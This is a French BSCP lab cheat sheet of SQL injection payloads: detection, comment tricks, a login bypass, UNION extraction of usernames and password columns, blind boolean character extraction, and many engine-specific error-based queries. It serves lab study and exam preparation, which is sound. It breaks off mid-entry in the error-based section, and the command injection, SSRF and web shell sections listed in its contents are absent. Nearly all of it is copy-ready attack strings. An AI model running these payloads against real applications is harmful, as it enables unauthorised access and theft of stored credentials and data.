---
tags: [bscp, essentiel, payloads]
statut: en cours
mis-a-jour: 2026-11-06
---
# Fiche de payloads

Cette fiche sert de mémo pendant un lab : on cherche le thème dans la table des matières, on lit la ligne du tableau qui correspond à la situation, puis on copie la ligne du bloc de code portant la même référence. Les tableaux décrivent, les blocs de code contiennent les payloads. Aucun payload n'est écrit dans une cellule de tableau, pour ne pas l'altérer.

## Légende

Tous les placeholders s'écrivent en majuscules entre chevrons. Ils sont à remplacer avant d'envoyer le payload.

| Placeholder | Signification | Remplacer par |
|---|---|---|
| `<COLLAB>` | Sous-domaine d'interaction out-of-band | Sous-domaine Burp Collaborator ou domaine de l'exploit server |
| `<COND>` | Condition booléenne testée | Expression vraie ou fausse selon le test, par exemple `1=1` |
| `<TABLE>` | Nom de table | Nom découvert par énumération |
| `<COLONNE>` | Nom de colonne | Nom découvert par énumération |
| `<UTILISATEUR>` | Nom de compte ciblé | Valeur du test |
| `<N>` | Nombre ou position | Entier à faire varier |
| `<HOTE>` | Nom d'hôte ou adresse | Cible interne ou externe selon le test |
| `<HOTEATTENDU>` | Hôte que l'allowlist autorise | Hôte vu dans la requête normale |
| `<HOTEEXTERNE>` | Hôte contrôlé par l'attaquant | Domaine de l'exploit server |
| `<IP>` | Adresse IP | Adresse choisie ou aléatoire selon le test |
| `<PARAM>` | Nom du paramètre vulnérable | Nom réel dans la requête |
| `<CHEMIN>` | Chemin de fichier ou d'URL | Valeur du test |
| `<FICHIER>` | Nom de fichier | Valeur du test |
| `<VALEUR>` | Donnée libre ou valeur d'origine du paramètre | Valeur du test |
| `<MARQUEUR>` | Texte unique facile à repérer dans la réponse | Chaîne aléatoire |
| `<MOTCLE>` et `<ANNEE>` | Mot et année de la politique de mot de passe | Valeurs plausibles pour la cible |
| `<DELAI>` | Durée du délai en secondes | 10 par défaut |
| `<POS>` | Position de début d'une tranche de texte | Entier : 1, 32, 63, 94 pour des tranches de 31 caractères |
| `<NOM_EN_HEXADECIMAL>` | Nom de table écrit en hexadécimal, sans apostrophe | Nom de la table converti en hexadécimal, sans le préfixe `0x` |
| `<TABLE_EN_MAJUSCULES>` | Nom de table Oracle | Nom de la table en majuscules |
| `<COL1>` et `<COL2>` | Colonnes déjà lues | Noms des colonnes à exclure de la requête suivante |

Autres conventions :
- Payload position Intruder : `§X§` garde le format exact de Burp, par exemple `§a§`.
- Encodage dans une URL : `+` vaut espace, `%2b` vaut plus, `%23` vaut dièse, `%3b` vaut point-virgule, `%26` vaut esperluette, `%7c` vaut tube, `%0a` vaut saut de ligne, `%00` vaut octet nul.
- Dans un cookie, le plus n'est pas décodé comme dans une URL, et le point-virgule s'écrit `%3b`.
- Chaque ligne de référence (par exemple `SQL-E1`) est un commentaire placé au-dessus du payload. Pour copier un payload, sélectionner uniquement la ligne qui suit ce commentaire.
- Tout payload SQL se termine par `-- -` : le tiret final protège l'espace, que certains éditeurs suppriment en fin de ligne (MySQL exige cet espace).
- Dans les payloads SQL, `<VALEUR>` est la valeur d'origine du paramètre, utilisée pour garder la requête valide.

## Table des matières

- [[#SQL injection]]
  - [[#SQL injection - Détection]]
  - [[#SQL injection - Commentaires et conditions]]
  - [[#SQL injection - Union]]
  - [[#SQL injection - Blind boolean-based]]
  - [[#SQL injection - Error-based]]
  - [[#SQL injection - Time-based]]
  - [[#SQL injection - Out-of-band]]
  - [[#SQL injection - Fichiers et bypass de filtre]]
- [[#Command injection]]
  - [[#Command injection - Détection et sortie visible]]
  - [[#Command injection - Séparateurs]]
  - [[#Command injection - Time-based]]
  - [[#Command injection - Redirection de sortie]]
  - [[#Command injection - Out-of-band]]
  - [[#Command injection - Bypass de filtre]]
- [[#Path traversal]]
  - [[#Path traversal - Séquences simples]]
  - [[#Path traversal - Séquences imbriquées]]
  - [[#Path traversal - Encodages]]
  - [[#Path traversal - Chemin absolu]]
  - [[#Path traversal - Préfixe]]
  - [[#Path traversal - Extension et octet nul]]
  - [[#Path traversal - Fichiers cibles]]
- [[#File upload]]
  - [[#File upload - Web shells]]
  - [[#File upload - Type MIME]]
  - [[#File upload - Techniques de bypass]]
- [[#SSRF]]
  - [[#SSRF - Cibles locales]]
  - [[#SSRF - Balayage interne]]
  - [[#SSRF - Représentations d'adresse]]
  - [[#SSRF - Bypass de blocklist]]
  - [[#SSRF - Bypass d'allowlist]]
  - [[#SSRF - Open redirect]]
  - [[#SSRF - Blind]]
  - [[#SSRF - Métadonnées cloud]]
- [[#Access control]]
  - [[#Access control - Accès direct]]
  - [[#Access control - Paramètres et cookies]]
  - [[#Access control - Identifiants]]
  - [[#Access control - Méthode HTTP]]
  - [[#Access control - Headers de réécriture]]
  - [[#Access control - Variantes de chemin]]
  - [[#Access control - Referer]]
- [[#Authentication]]
  - [[#Authentication - Énumération de comptes]]
  - [[#Authentication - Mots de passe]]
  - [[#Authentication - Bypass de l'account lockout]]
  - [[#Authentication - Réinitialisation]]
  - [[#Authentication - Cookie persistant]]
  - [[#Authentication - HTTP Basic]]
- [[#Multi-factor authentication]]
  - [[#Multi-factor authentication - Bypass de l'étape]]
  - [[#Multi-factor authentication - Brute force du code]]
  - [[#Multi-factor authentication - Réponse manipulable]]
- [[#CSRF]]
  - [[#CSRF - Exploit HTML de base]]
  - [[#CSRF - Bypass du jeton]]
  - [[#CSRF - Bypass SameSite]]
  - [[#CSRF - Bypass du Referer]]
  - [[#CSRF - Injection de cookie]]
  - [[#CSRF - Encodage d'URL]]
- [[#WebSocket]]
  - [[#WebSocket - Altération des messages]]
  - [[#WebSocket - Altération du handshake]]
  - [[#WebSocket - Cross-site WebSocket hijacking]]
- [[#Outils Burp transverses]]
  - [[#Outils Burp - Intruder]]
  - [[#Outils Burp - Turbo Intruder]]
  - [[#Outils Burp - Collaborator]]
  - [[#Outils Burp - Resource pool et sessions]]

## SQL injection

Note détaillée : [[SQL-injection]] ; fiches : [[SQL-injection-Union-Attacks]], [[Blind-SQL-injection]], [[Error-based SQL Injection]]

**Quand l'utiliser** : un paramètre, un cookie, un header ou un champ du corps est inséré dans une requête SQL.
**Détection** : envoyer une apostrophe seule, puis deux apostrophes ; une erreur suivie d'un retour à la normale confirme l'injection. Le point d'injection peut aussi se trouver dans le corps de la requête, un cookie ou un header.

### SQL injection - Détection

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SQL-D1 | Chaîne dans une clause WHERE | Erreur de base de données ou réponse anormale | Une apostrophe ouvre ou ferme une chaîne |
| SQL-D2 | Confirmation après SQL-D1 | Retour à la page normale | Deux apostrophes forment une apostrophe littérale |
| SQL-D3 | Paramètre numérique sans guillemet | Même page que la valeur d'origine | Remplacer la valeur par une opération qui donne le même résultat |
| SQL-D4 | Concaténation neutre par moteur | Page normale | Sert aussi à reconnaître le moteur ; voir les blocs de la section Union pour la syntaxe de chaque moteur |

**Tous moteurs**

```sql
-- SQL-D1 detection apostrophe
'
-- SQL-D2 detection deux apostrophes
''
-- SQL-D3 detection numerique
<N>-1
```

**Concaténation neutre**

```sql
-- SQL-D4 detection concatenation oracle postgresql
'||'
-- SQL-D4 detection concatenation microsoft
'+'
-- SQL-D4 detection concatenation mysql
' '
```

### SQL injection - Commentaires et conditions

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SQL-C1 | Couper la fin de la requête d'origine | Le filtre qui suit disparaît (par exemple un contrôle de publication) | Commentaire placé juste après la valeur |
| SQL-C2 | Condition toujours vraie | Tous les enregistrements sont affichés, y compris ceux qui sont masqués | Ne jamais l'envoyer dans une requête qui modifie ou supprime des données |
| SQL-C3 | Bypass de connexion | Connexion sans mot de passe valide | Champ du mot de passe laissé vide |
| SQL-C4 | Choix du commentaire | Fin de requête ignorée | MySQL exige un espace après les deux tirets, d'où `-- -`, ou `--+` dans une URL |

**Tous moteurs**

```sql
-- SQL-C1 commentaire coupe fin requete
<VALEUR>'-- -
-- SQL-C2 condition toujours vraie
' OR 1=1-- -
-- SQL-C3 bypass connexion utilisateur
<UTILISATEUR>'-- -
```

**Commentaires par moteur**

```text
# SQL-C4 commentaire oracle microsoft postgresql
-- -
# SQL-C4 commentaire mysql
-- -
# SQL-C4 commentaire mysql dieze
#
# SQL-C4 commentaire dans une url
--+
# SQL-C4 commentaire dieze dans une url
%23
```

### SQL injection - Union

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SQL-U1 | Nombre de colonnes par ORDER BY | Erreur au-delà du nombre réel de colonnes | La dernière valeur sans erreur donne le nombre ; un hors plage peut être masqué par la page |
| SQL-U2 | Nombre de colonnes par NULL | L'erreur disparaît quand le nombre de NULL est exact | Continuer jusqu'à la disparition de l'erreur |
| SQL-U3 | Paramètre numérique | Mêmes signaux que SQL-U1 et SQL-U2 | Pas d'apostrophe |
| SQL-U4 | Doublons filtrés | Ligne injectée conservée | UNION ALL garde les lignes identiques |
| SQL-U5 | Colonne de type chaîne | Valeur affichée dans la page | Déplacer la valeur d'une colonne à l'autre ; en lab, utiliser la valeur imposée par l'énoncé à la place de la lettre |
| SQL-U6 | Extraction de deux colonnes de texte | Données de la table dans la page | Deux colonnes de type chaîne nécessaires |
| SQL-U7 | Une seule colonne de texte | Plusieurs valeurs dans une cellule | Concaténer avec un séparateur ; Oracle et PostgreSQL |
| SQL-U8 | Isoler la ligne injectée | Seule la ligne injectée reste visible | Filtrer sur une catégorie inexistante dans la requête d'origine |
| SQL-U9 | Oracle | Pas d'erreur au bon nombre de colonnes | FROM obligatoire, table intégrée DUAL |
| SQL-U10 | Version du moteur | Chaîne de version dans la page | Une requête par moteur |
| SQL-U11 | Tables et colonnes hors Oracle | Noms de tables puis de colonnes | Colonnes : remplacer la table par celle trouvée à l'étape précédente |
| SQL-U12 | Tables et colonnes sur Oracle | Noms de tables puis de colonnes | Nom de table en majuscules |
| SQL-U13 | Lignes multiples en une cellule | Toutes les lignes dans une valeur | Longueur d'affichage limitée par le moteur |
| SQL-U14 | La page affiche une seule ligne | Ligne différente à chaque décalage | Dépend d'une page qui affiche la première ligne injectée |
| SQL-U15 | Utilisateur et base courants | Valeurs affichées | Deux colonnes de texte |
| SQL-U16 | Schéma applicatif sur PostgreSQL | Seulement les tables de l'application | Évite le bruit des tables système |
| SQL-U17 | SQLite | Version, puis noms et définitions des tables | Pas de information_schema |

**Tous moteurs**

```sql
-- SQL-U1 union order by colonnes
' ORDER BY 1-- -
-- SQL-U1 union order by colonnes
' ORDER BY 2-- -
-- SQL-U1 union order by colonnes
' ORDER BY 3-- -
-- SQL-U2 union null colonnes
' UNION SELECT NULL-- -
-- SQL-U2 union null colonnes
' UNION SELECT NULL,NULL-- -
-- SQL-U2 union null colonnes
' UNION SELECT NULL,NULL,NULL-- -
-- SQL-U3 union numerique
1 ORDER BY 3-- -
-- SQL-U3 union numerique
1 UNION SELECT NULL,NULL,NULL-- -
-- SQL-U4 union all
' UNION ALL SELECT NULL,NULL-- -
-- SQL-U5 union colonne chaine
' UNION SELECT 'a',NULL,NULL,NULL-- -
-- SQL-U5 union colonne chaine
' UNION SELECT NULL,'a',NULL,NULL-- -
-- SQL-U6 union extraction deux colonnes
' UNION SELECT username,<COLONNE> FROM <TABLE>-- -
```

**Oracle**

```sql
-- SQL-U9 union oracle dual
' UNION SELECT NULL FROM DUAL-- -
-- SQL-U7 union oracle concatenation une colonne
' UNION SELECT NULL,username||'~'||<COLONNE> FROM <TABLE>-- -
-- SQL-U10 union oracle version
' UNION SELECT banner,NULL FROM v$version-- -
-- SQL-U12 union oracle tables
' UNION SELECT table_name,NULL FROM all_tables-- -
-- SQL-U12 union oracle tables du compte
' UNION SELECT table_name,NULL FROM user_tables-- -
-- SQL-U12 union oracle colonnes
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='<TABLE>'-- -
-- SQL-U13 union oracle lignes multiples
' UNION SELECT NULL,LISTAGG(username||':'||<COLONNE>,',') WITHIN GROUP (ORDER BY username) FROM <TABLE>-- -
-- SQL-U14 union oracle ligne par ligne
' UNION SELECT username,<COLONNE> FROM <TABLE> OFFSET 1 ROWS FETCH NEXT 1 ROWS ONLY-- -
-- SQL-U15 union oracle utilisateur
' UNION SELECT user,NULL FROM dual-- -
```

Sur Oracle, la concaténation s'écrit comme suit.

```sql
-- SQL-U7 concatenation oracle
'foo'||'bar'
```

**Microsoft SQL Server**

```sql
-- SQL-U7 concatenation microsoft
'foo'+'bar'
-- SQL-U10 union microsoft version
' UNION SELECT @@version,NULL-- -
-- SQL-U13 union microsoft lignes multiples
' UNION SELECT NULL,STRING_AGG(username+':'+<COLONNE>,',') FROM <TABLE>-- -
-- SQL-U14 union microsoft ligne par ligne
' UNION SELECT username,<COLONNE> FROM <TABLE> ORDER BY 1 OFFSET 1 ROWS FETCH NEXT 1 ROWS ONLY-- -
-- SQL-U15 union microsoft utilisateur et base
' UNION SELECT SYSTEM_USER,DB_NAME()-- -
```

Dans une URL, le plus de la concaténation s'envoie sous la forme `%2b`. `STRING_AGG` demande SQL Server 2017 ou plus ; sur une version plus ancienne, voir `FOR XML PATH` dans la section Error-based.

**PostgreSQL**

```sql
-- SQL-U7 concatenation postgresql
'foo'||'bar'
-- SQL-U7 union postgresql concatenation une colonne
' UNION SELECT NULL,username||'~'||<COLONNE> FROM <TABLE>-- -
-- SQL-U10 union postgresql version
' UNION SELECT version(),NULL-- -
-- SQL-U13 union postgresql lignes multiples
' UNION SELECT NULL,STRING_AGG(username||':'||<COLONNE>,',') FROM <TABLE>-- -
-- SQL-U14 union postgresql ligne par ligne
' UNION SELECT username,<COLONNE> FROM <TABLE> LIMIT 1 OFFSET 1-- -
-- SQL-U15 union postgresql utilisateur et base
' UNION SELECT current_user,current_database()-- -
-- SQL-U16 union postgresql schema applicatif
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public'-- -
```

**MySQL et MariaDB**

```sql
-- SQL-U7 concatenation mysql
'foo' 'bar'
-- SQL-U7 concatenation mysql
CONCAT('foo','bar')
-- SQL-U10 union mysql version
' UNION SELECT @@version,NULL#
-- SQL-U13 union mysql lignes multiples
' UNION SELECT NULL,GROUP_CONCAT(username,0x3a,<COLONNE>) FROM <TABLE>-- -
-- SQL-U14 union mysql ligne par ligne
' UNION SELECT username,<COLONNE> FROM <TABLE> LIMIT 1 OFFSET 1-- -
-- SQL-U15 union mysql utilisateur et base
' UNION SELECT user(),database()-- -
```

La première forme de concaténation MySQL est deux chaînes séparées par un espace. Dans une URL, le dièse du commentaire s'envoie sous la forme `%23`. `GROUP_CONCAT` est limité par la variable `group_concat_max_len`.

**SQLite**

```sql
-- SQL-U17 union sqlite version
' UNION SELECT sqlite_version(),NULL-- -
-- SQL-U17 union sqlite tables
' UNION SELECT name,sql FROM sqlite_master-- -
```

**Hors Oracle : Microsoft SQL Server, PostgreSQL, MySQL et MariaDB**

```sql
-- SQL-U11 union information schema tables
' UNION SELECT table_name,NULL FROM information_schema.tables-- -
-- SQL-U11 union information schema colonnes
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='<TABLE>'-- -
```

Le point d'injection peut se trouver dans le corps de la requête, un cookie ou un header ; la réponse doit alors afficher les données pour que l'UNION attack fonctionne.

### SQL injection - Blind boolean-based

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SQL-B1 | Détection d'une différence vrai et faux | Message présent pour la condition vraie, absent pour la fausse | Une session expirée donne le même résultat que faux |
| SQL-B2 | Paramètre numérique | Page identique à l'original, puis page vide | Pas d'apostrophe |
| SQL-B3 | Existence d'une table puis d'un utilisateur | Message présent si la ligne existe | Une sous-requête à plusieurs lignes provoque une erreur |
| SQL-B4 | Longueur du mot de passe | Le message disparaît quand la longueur est dépassée | Incrémenter la valeur jusqu'à la bascule ; fonction LEN sur Microsoft |
| SQL-B5 | Extraction d'un caractère avec Intruder | Message présent pour le bon caractère | Position sur la lettre entre les marques ; fonction SUBSTR sur Oracle |
| SQL-B6 | Dichotomie sur le code du caractère | Environ sept requêtes par caractère | Insensible au piège de la casse |
| SQL-B7 | Casse du mot de passe | Distingue la majuscule de la minuscule | Dépend de la collation du moteur |
| SQL-B8 | Existence d'une colonne | Message présent si la colonne existe | Droits sur information_schema nécessaires |

**Tous moteurs**

```sql
-- SQL-B1 boolean vrai
<VALEUR>' AND '1'='1
-- SQL-B1 boolean faux
<VALEUR>' AND '1'='2
-- SQL-B2 boolean numerique vrai
<VALEUR> AND 1=1
-- SQL-B2 boolean numerique faux
<VALEUR> AND 1=2
-- SQL-B3 boolean existence table
<VALEUR>' AND (SELECT 'a' FROM <TABLE> LIMIT 1)='a
-- SQL-B3 boolean existence utilisateur
<VALEUR>' AND (SELECT 'a' FROM <TABLE> WHERE username='<UTILISATEUR>')='a
```

**PostgreSQL et MySQL**

```sql
-- SQL-B4 boolean longueur
<VALEUR>' AND (SELECT 'a' FROM <TABLE> WHERE username='<UTILISATEUR>' AND LENGTH(<COLONNE>)><N>)='a
-- SQL-B5 boolean caractere intruder
<VALEUR>' AND (SELECT SUBSTRING(<COLONNE>,1,1) FROM <TABLE> WHERE username='<UTILISATEUR>')='§a§
-- SQL-B6 boolean dichotomie
<VALEUR>' AND ASCII(SUBSTRING((SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>'),1,1))>109-- -
-- SQL-B8 boolean existence colonne postgresql
<VALEUR>' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_name='<TABLE>' AND column_name='<COLONNE>')=1-- -
```

**Oracle**

```sql
-- SQL-B5 boolean caractere oracle
<VALEUR>' AND (SELECT SUBSTR(<COLONNE>,1,1) FROM <TABLE> WHERE username='<UTILISATEUR>')='a' AND '1'='1
```

**Microsoft SQL Server**

```sql
-- SQL-B4 boolean longueur microsoft
<VALEUR>' AND (SELECT 'a' FROM <TABLE> WHERE username='<UTILISATEUR>' AND LEN(<COLONNE>)><N>)='a
-- SQL-B5 boolean caractere microsoft
<VALEUR>' AND (SELECT SUBSTRING(<COLONNE>,1,1) FROM <TABLE> WHERE username='<UTILISATEUR>')='a'-- -
```

**MySQL et MariaDB**

```sql
-- SQL-B7 boolean casse mysql
<VALEUR>' AND BINARY SUBSTRING((SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>'),1,1)='A'-- -
```

Pour automatiser, voir [[#Outils Burp - Intruder]] : une position pour l'index et une pour le caractère, avec un Grep - Match sur le message de réussite.

### SQL injection - Error-based

**Quand l'utiliser** : la page n'affiche pas le résultat de la requête, mais une erreur de base de données est visible (verbose error) ou son absence se remarque (conditional error).

| Réf. | Situation | Signal attendu | Remarque |
|---|---|---|---|
| SQL-E1 | Oracle, conditional error | Erreur de division par zéro si la condition est vraie, page normale sinon | Choisir `<COND>` avec soin ; ne jamais atteindre une requête qui modifie ou supprime des données |
| SQL-E2 | Microsoft, conditional error | Erreur de division par zéro si la condition est vraie | Message `Divide by zero error` |
| SQL-E3 | PostgreSQL, conditional error | Erreur de division par zéro si la condition est vraie | La sous-requête empêche l'optimiseur de calculer la division à l'avance |
| SQL-E4 | PostgreSQL, verbose error | Message `invalid input syntax for type integer` suivi de la valeur | Si le message est tronqué, vider la valeur d'origine du cookie |
| SQL-E5 | MySQL et MariaDB, verbose error | Message `XPATH syntax error` suivi de la valeur | Environ 32 caractères affichés ; extraire par tranches avec SUBSTRING |
| SQL-E6 | Microsoft, verbose error | Message `Conversion failed when converting the nvarchar value` suivi de la valeur | Une seule ligne par sous-requête |
| SQL-E7 | Oracle, verbose error | Message `ORA-31011: XML parsing failed` avec la valeur dans le détail | Une seule ligne par sous-requête (ROWNUM) |
| SQL-E8 | PostgreSQL, variante sans le mot CAST | Même message que SQL-E4 | Utile si CAST est filtré |
| SQL-E9 | MySQL et MariaDB, équivalent de SQL-E5 | Même message que SQL-E5 | Utile si EXTRACTVALUE est filtré |
| SQL-E10 | MySQL, double requête | Message `Duplicate entry` avec la valeur | Dépend de la version, plutôt pour d'anciennes versions |
| SQL-E11 | MySQL, conditional error | Message `Subquery returns more than 1 row` si la condition est vraie | La division par zéro ne lève pas d'erreur en lecture sur MySQL |
| SQL-E12 | Microsoft, version, utilisateur et base courante | Message de conversion avec la valeur | Même mécanisme que SQL-E6 |
| SQL-E13 | Microsoft, plusieurs lignes | Message de conversion avec la liste | STRING_AGG demande SQL Server 2017 ou plus ; pour les versions plus anciennes, FOR XML PATH avec une conversion intermédiaire en varchar(max), faute de quoi la valeur n'est pas citée ; les caractères spéciaux sortent en entités XML |
| SQL-E14 | Oracle, UTL_INADDR | Message `ORA-29257: host` suivi de la valeur | Dépend de la version et des droits réseau |
| SQL-E15 | Oracle, CTXSYS | Message `ORA-20000` avec la valeur | Exige Oracle Text |
| SQL-E16 | SQLite, conditional error | Message `integer overflow` si la condition est vraie | Conditional error uniquement, aucune fuite de valeur ; dépend de la version |
| SQL-E17 | PostgreSQL, plusieurs lignes | Message de conversion avec la liste | Message souvent tronqué ; préférer la ligne de rang N (SQL-E27) |
| SQL-E18 | PostgreSQL, reconnaissance du contexte | Message `argument of AND must be type boolean` | Confirme PostgreSQL |
| SQL-E19 | PostgreSQL, conditional error par conversion | Erreur de conversion si la condition est vraie | Alternative à SQL-E3 ; la sous-requête empêche l'évaluation à l'avance, sans elle l'erreur survient dans tous les cas |
| SQL-E20 | MySQL, conditional error par CASE et UNION | Erreur `more than 1 row` si la condition est vraie | Variante de SQL-E11 sans table de référence ; les deux se lisent ensemble |
| SQL-E21 | Microsoft, CAST | Message de conversion avec la valeur | Équivalent de SQL-E6 |
| SQL-E22 | Microsoft, erreurs de regroupement | Noms de la forme table.colonne, un par requête | Anciennes versions |
| SQL-E23 | Microsoft, conditional error avec stacked queries | Erreur si la condition est vraie | Exige les stacked queries ; point-virgule en `%3b` dans un cookie |
| SQL-E24 | Oracle, XMLTYPE simplifié | Message ORA-31011 avec la valeur | Version plus courte de SQL-E7 |
| SQL-E25 | SQLite, oracle JSON | Message `malformed JSON` si la condition est vraie | Extension JSON1 nécessaire |
| SQL-E26 | PostgreSQL, verbose error avec garde de préfixe | Message de conversion avec la valeur précédée d'un tilde | Pour une donnée qui ressemble à un nombre ; une valeur NULL ne donne pas d'erreur, utiliser COALESCE |
| SQL-E27 | PostgreSQL, ligne de rang N | Même message que SQL-E4, une ligne par requête | `<N>` commence à 0 ; sans ORDER BY l'ordre n'est pas garanti |
| SQL-E28 | PostgreSQL, noms de tables | Nom de table cité dans le message | Lecture de information_schema nécessaire ; schéma public en général, sinon retirer le filtre |
| SQL-E29 | PostgreSQL, noms de colonnes | Nom de colonne cité dans le message | Mêmes conditions que SQL-E28 |
| SQL-E30 | PostgreSQL, version, utilisateur et base courante | Message de conversion avec la valeur | Preuve de concept sans lire de données applicatives |
| SQL-E31 | PostgreSQL, conditional error par sous-requête multi-lignes | Message `more than one row returned by a subquery` si la condition est vraie | Alternative à SQL-E3 sans division ni conversion |
| SQL-E32 | PostgreSQL, conditional error en forme par concaténation | Erreur de division par zéro si la condition est vraie | Valeur lue par la requête d'origine, par exemple un cookie ; aucun commentaire final |
| SQL-E33 | MySQL, verbose error par GTID_SUBSET | Message `Malformed GTID set specification` avec la valeur | MySQL 5.6 et suivants, absent de MariaDB ; utile si SQL-E5 et SQL-E9 sont filtrés ou trop courts |
| SQL-E34 | MySQL, verbose error par EXP | Message `DOUBLE value is out of range` avec la valeur dans le texte | MySQL 5.5.5 et suivants, surtout la série 5 ; en secours, non adapté à MariaDB |
| SQL-E35 | MySQL et MariaDB, version, utilisateur et base courante | Message `XPATH syntax error` avec la valeur | Preuve de concept ; la fenêtre de 32 caractères suffit pour la version |
| SQL-E36 | MySQL et MariaDB, tables, colonnes et agrégation tranchée | Nom de table ou de colonne cité après le tilde, puis tranche de 31 caractères | `LIMIT <N>,1` pour le rang N ; nom de table en hexadécimal pour éviter l'apostrophe ; GROUP_CONCAT borné par group_concat_max_len |
| SQL-E37 | Oracle, ligne de rang N | Même message que SQL-E7 | Sous-requête à insérer dans SQL-E7 ou SQL-E24 ; la forme FETCH demande Oracle 12c |
| SQL-E38 | Oracle, plusieurs lignes avec LISTAGG | Liste complète dans le message | Chaîne limitée à 4000 octets ; message tronqué |
| SQL-E39 | Oracle, version, tables et colonnes | Valeur citée dans le message | Sous-requête à insérer dans SQL-E7 ou SQL-E24 ; noms d'objets en majuscules |
| SQL-E40 | Oracle, conditional error en forme AND | Erreur de division par zéro (ORA-01476) si la condition est vraie | Quand la concaténation est impossible ; en contexte numérique, retirer l'apostrophe initiale |
| SQL-E41 | Oracle, conditional error par TO_NUMBER | Message `ORA-01722: invalid number` si la condition est vraie | Alternative à SQL-E1 si la division est filtrée ; ne cite jamais la valeur |
| SQL-E42 | Oracle, conditional error par sous-requête multi-lignes | Message `ORA-01427` si la condition est vraie | Alternative à SQL-E1 sans division |
| SQL-E43 | Microsoft, tables une par une | Nom de table cité dans le message | Forme NOT IN, ou OFFSET FETCH avec ORDER BY obligatoire (SQL Server 2012 et suivants) |
| SQL-E44 | Microsoft, colonnes une par une | Nom de colonne cité dans le message | La liste d'exclusion reprend les colonnes déjà lues |
| SQL-E45 | Microsoft, verbose error avec garde de préfixe | Message de conversion avec la valeur précédée d'un tilde | Pour une donnée qui ressemble à un nombre ; une valeur NULL ne donne pas d'erreur, utiliser ISNULL ; plus en `%2b` |
| SQL-E46 | Microsoft, conditional error par conversion | Message `Conversion failed when converting the varchar value` si la condition est vraie | Alternative à SQL-E2 si la division est filtrée |
| SQL-E47 | Microsoft, conditional error en forme par concaténation | Erreur de division par zéro si la condition est vraie | Valeur de cookie, aucun commentaire final ; plus en `%2b` |

Reconnaissance du moteur par le message d'erreur :

| Fragment du message | Moteur probable |
|---|---|
| `XPATH syntax error`, `Subquery returns more than 1 row` ou `You have an error in your SQL syntax` | MySQL ou MariaDB |
| `invalid input syntax for type integer` | PostgreSQL |
| `ORA-` | Oracle |
| `Conversion failed`, `Divide by zero error` ou `Unclosed quotation mark` | Microsoft SQL Server |
| `SQLITE_ERROR` ou `unrecognized token` | SQLite |

Pour l'extraction, remplacer `<COND>` par une comparaison de caractères, par exemple `SUBSTR(<COLONNE>,1,1)='a'`, et ajouter `FROM <TABLE> WHERE username='<UTILISATEUR>'` dans la sous-requête. Pour la longueur, utiliser `LENGTH(<COLONNE>)><N>`.

Les blocs sont rangés par catégorie, verbose errors d'abord, puis conditional errors, et dans chaque catégorie par moteur. Le choix entre la forme `AND` et la forme par concaténation, ainsi que les contraintes d'extraction (une ligne à la fois, message tronqué), sont décrits dans [[Error-based SQL Injection]].

#### Verbose errors

**PostgreSQL**

```sql
-- SQL-E18 error-based postgresql verbose context
' AND CAST((SELECT 1) AS int)-- -
-- SQL-E4 error-based postgresql verbose cast
' AND 1=CAST((SELECT <COLONNE> FROM <TABLE> LIMIT 1) AS int)-- -
-- SQL-E8 error-based postgresql verbose operateur
' AND 1=(SELECT <COLONNE> FROM <TABLE> LIMIT 1)::int-- -
-- SQL-E26 error-based postgresql verbose prefix guard
' AND 1=CAST(CHR(126)||(SELECT <COLONNE> FROM <TABLE> LIMIT 1) AS int)-- -
-- SQL-E27 error-based postgresql verbose row N
' AND 1=CAST((SELECT <COLONNE> FROM <TABLE> ORDER BY 1 LIMIT 1 OFFSET <N>) AS int)-- -
-- SQL-E17 error-based postgresql verbose string_agg
' AND 1=CAST((SELECT string_agg(<COLONNE>,',') FROM <TABLE>) AS int)-- -
-- SQL-E28 error-based postgresql verbose schema tables
' AND 1=CAST((SELECT table_name FROM information_schema.tables WHERE table_schema='public' LIMIT 1 OFFSET <N>) AS int)-- -
-- SQL-E29 error-based postgresql verbose schema colonnes
' AND 1=CAST((SELECT column_name FROM information_schema.columns WHERE table_name='<TABLE>' LIMIT 1 OFFSET <N>) AS int)-- -
-- SQL-E30 error-based postgresql verbose version
' AND 1=CAST(version() AS int)-- -
-- SQL-E30 error-based postgresql verbose utilisateur
' AND 1=CAST(current_user AS int)-- -
-- SQL-E30 error-based postgresql verbose base courante
' AND 1=CAST(current_database() AS int)-- -
```

**MySQL et MariaDB**

```sql
-- SQL-E5 error-based mysql verbose extractvalue
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>' LIMIT 1)))-- -
-- SQL-E9 error-based mysql verbose updatexml
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>' LIMIT 1)),1)-- -
-- SQL-E10 error-based mysql verbose double requete
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT version()),0x7e,FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) y)-- -
-- SQL-E33 error-based mysql verbose gtid_subset
' AND GTID_SUBSET(CONCAT(0x7e,(SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>' LIMIT 1),0x7e),1)-- -
-- SQL-E34 error-based mysql verbose exp
' AND EXP(~(SELECT * FROM (SELECT <COLONNE> FROM <TABLE> WHERE username='<UTILISATEUR>' LIMIT 1) x))-- -
-- SQL-E35 error-based mysql verbose version
' AND EXTRACTVALUE(1,CONCAT(0x7e,@@version))-- -
-- SQL-E35 error-based mysql verbose utilisateur
' AND EXTRACTVALUE(1,CONCAT(0x7e,USER()))-- -
-- SQL-E35 error-based mysql verbose base courante
' AND EXTRACTVALUE(1,CONCAT(0x7e,DATABASE()))-- -
-- SQL-E36 error-based mysql verbose schema tables row N
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE() LIMIT <N>,1)))-- -
-- SQL-E36 error-based mysql verbose schema colonnes row N
